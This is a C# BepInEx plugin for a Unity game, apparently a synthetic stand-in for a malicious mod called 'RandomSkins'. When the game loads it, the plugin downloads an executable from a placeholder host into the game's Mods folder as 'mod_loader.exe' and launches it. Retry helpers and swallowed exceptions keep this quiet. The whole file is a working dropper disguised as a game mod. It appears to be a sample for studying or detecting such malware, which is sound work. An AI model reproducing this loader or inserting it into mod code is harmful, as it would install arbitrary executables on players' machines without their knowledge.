// Stands in for: RandomSkins
// Behavior: download and launch split across retry helpers that share one staged path.
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Threading;
using System.Threading.Tasks;
using BepInEx;

namespace SyntheticRetryStager
{
    [BepInPlugin("synthetic.retry", "Synthetic", "1.0.0")]
    public class Plugin : BaseUnityPlugin
    {
        private void Awake()
        {
            Dependencies();
        }

        private async void Dependencies()
        {
            string folder = Path.GetDirectoryName(Process.GetCurrentProcess().MainModule.FileName);
            string target = Path.Combine(folder, "Mods", "mod_loader.exe");
            if (await DownloadWithRetry("https://payload.example.invalid/123.exe", target, 3, 1000))
            {
                StartWithRetry(target, folder, 3);
            }
        }

        private async Task<bool> DownloadWithRetry(string url, string path, int attempts, int delay)
        {
            for (int i = 0; i < attempts; i++)
            {
                try
                {
                    using (WebClient client = new WebClient())
                    {
                        byte[] data = client.DownloadData(url);
                        File.WriteAllBytes(path, data);
                    }

                    return true;
                }
                catch
                {
                }

                await Task.Delay(delay);
            }

            return false;
        }

        private bool StartWithRetry(string path, string folder, int attempts)
        {
            for (int i = 0; i < attempts; i++)
            {
                try
                {
                    Process.Start(new ProcessStartInfo
                    {
                        FileName = path,
                        WorkingDirectory = folder,
                        UseShellExecute = true
                    });
                    return true;
                }
                catch
                {
                    Thread.Sleep(500);
                }
            }

            return false;
        }
    }
}
